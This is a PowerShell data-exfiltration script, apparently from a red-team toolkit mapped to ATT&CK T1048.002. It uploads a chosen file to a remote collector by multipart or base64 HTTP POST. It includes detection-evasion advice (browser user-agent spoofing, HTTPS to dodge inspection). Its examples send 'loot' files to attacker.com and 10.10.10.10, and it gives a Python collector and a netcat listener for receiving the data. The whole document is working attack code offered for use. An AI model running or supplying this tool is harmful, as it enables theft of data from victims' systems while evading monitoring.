#Requires -Version 5.1
# ATT&CK: T1048.002 - Exfiltration Over Web Service
# OPSEC: Triggers 4104 (ScriptBlock logging). HTTP/HTTPS traffic blends with normal web traffic.
#        Default PS user-agent ("Microsoft-CryptoAPI" or "WindowsPowerShell") may be flagged —
#        use -UserAgent to mimic a browser. Multipart POST may trip DLP on content inspection.
#        HTTPS (-Url https://...) encrypts payload in transit.

Set-StrictMode -Version Latest
$ErrorActionPreference = "Stop"

param(
    [Parameter(Mandatory)][string]$File,
    [Parameter(Mandatory)][string]$Url,
    [string]$FieldName  = "file",
    [switch]$Base64,
    [string]$UserAgent  = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    [hashtable]$Headers = @{},
    [int]$TimeoutSec    = 30,
    [switch]$Help
)

if ($Help) {
    Get-Help $MyInvocation.MyCommand.Path -Detailed
    exit 1
}

<#
.SYNOPSIS
    HTTP POST exfiltration using Invoke-WebRequest. No external tools required.

.DESCRIPTION
    Posts a file to a collector endpoint. Two modes:
    - Multipart form upload (default) — compatible with most web collectors and HTTP servers.
    - Base64 raw POST (-Base64) — encodes the entire file and sends as a form field value;
      simpler receiver parsing, avoids multipart MIME boundary inspection.
    Supports custom headers for authentication tokens, custom user-agent for blending, and HTTPS.

.PARAMETER File
    Path to the file to exfiltrate.

.PARAMETER Url
    Collector URL (e.g. http://10.10.10.10:8080/collect or https://attacker.com/up).

.PARAMETER FieldName
    Multipart form field name. Default: file.

.PARAMETER Base64
    Encode the file as base64 and send as a raw POST body field instead of multipart.

.PARAMETER UserAgent
    HTTP User-Agent header. Default: Chrome-like string to blend with browser traffic.

.PARAMETER Headers
    Additional headers as a hashtable (e.g. @{"Authorization"="Bearer token"; "X-ID"="123"}).

.PARAMETER TimeoutSec
    Request timeout. Default: 30.

.EXAMPLE
    # Multipart upload
    .\http_exfil.ps1 -File C:\Windows\Temp\loot.txt -Url http://10.10.10.10:8080/collect

    # Base64 POST body — simpler receiver
    .\http_exfil.ps1 -File C:\data.zip -Url http://10.10.10.10:8080/collect -Base64

    # Custom headers, HTTPS
    .\http_exfil.ps1 -File C:\loot.txt -Url https://attacker.com/up -Headers @{"X-Token"="s3cr3t"}

Receiver setup:
    # Python minimal collector
    python3 -c "
import http.server
class H(http.server.BaseHTTPRequestHandler):
    def do_POST(self):
        n=int(self.headers['Content-Length'])
        open('recv','ab').write(self.rfile.read(n))
        self.send_response(200); self.end_headers()
    def log_message(self,*a): pass
http.server.HTTPServer(('0.0.0.0',8080),H).serve_forever()"

    # Netcat — captures raw HTTP request including headers
    nc -lvnp 8080
#>

if (-not (Test-Path $File)) {
    Write-Host "[-] File not found: $File" -ForegroundColor Red
    exit 2
}

$fileInfo = Get-Item $File
Write-Host "[*] Exfiltrating $File ($($fileInfo.Length) bytes) → $Url" -ForegroundColor Yellow

$reqHeaders = @{ "User-Agent" = $UserAgent } + $Headers

try {
    if ($Base64) {
        Write-Host "    Mode: base64 POST body" -ForegroundColor White
        $bytes   = [System.IO.File]::ReadAllBytes($File)
        $encoded = [Convert]::ToBase64String($bytes)
        $body    = "data=$([Uri]::EscapeDataString($encoded))"

        $resp = Invoke-WebRequest -Uri $Url `
                                  -Method POST `
                                  -Body $body `
                                  -Headers $reqHeaders `
                                  -UseBasicParsing `
                                  -TimeoutSec $TimeoutSec `
                                  -ErrorAction Stop
    } else {
        Write-Host "    Mode: multipart form upload (field: $FieldName)" -ForegroundColor White

        # Build multipart manually — Invoke-WebRequest doesn't have a -Form -InFile parameter
        # on all PS 5.1 versions, so we use WebClient for reliable multipart boundary handling
        $boundary = [System.Guid]::NewGuid().ToString("N")
        $fileBytes = [System.IO.File]::ReadAllBytes($File)
        $fileName  = $fileInfo.Name

        $header = [System.Text.Encoding]::UTF8.GetBytes(
            "--$boundary`r`nContent-Disposition: form-data; name=`"$FieldName`"; filename=`"$fileName`"`r`nContent-Type: application/octet-stream`r`n`r`n"
        )
        $footer = [System.Text.Encoding]::UTF8.GetBytes("`r`n--$boundary--`r`n")

        $ms = [System.IO.MemoryStream]::new()
        $ms.Write($header, 0, $header.Length)
        $ms.Write($fileBytes, 0, $fileBytes.Length)
        $ms.Write($footer, 0, $footer.Length)
        $postData = $ms.ToArray()
        $ms.Dispose()

        $reqHeaders["Content-Type"] = "multipart/form-data; boundary=$boundary"

        $wc = [System.Net.WebClient]::new()
        foreach ($h in $reqHeaders.GetEnumerator()) { $wc.Headers[$h.Key] = $h.Value }
        $wc.UploadData($Url, "POST", $postData) | Out-Null
        $wc.Dispose()

        Write-Host "[+] Delivered — multipart upload complete." -ForegroundColor Green
        return
    }

    if ($resp.StatusCode -ge 200 -and $resp.StatusCode -lt 300) {
        Write-Host "[+] Delivered — HTTP $($resp.StatusCode)" -ForegroundColor Green
    } else {
        Write-Host "[-] Server responded with HTTP $($resp.StatusCode)" -ForegroundColor Red
        exit 2
    }
} catch [System.Net.WebException] {
    if ($_.Exception.Response) {
        $code = [int]$_.Exception.Response.StatusCode
        Write-Host "[-] HTTP error: $code — $($_.Exception.Message)" -ForegroundColor Red
    } else {
        Write-Host "[-] Network error: $($_.Exception.Message)" -ForegroundColor Red
    }
    exit 2
} catch {
    Write-Host "[-] Error: $($_.Exception.Message)" -ForegroundColor Red
    exit 1
}
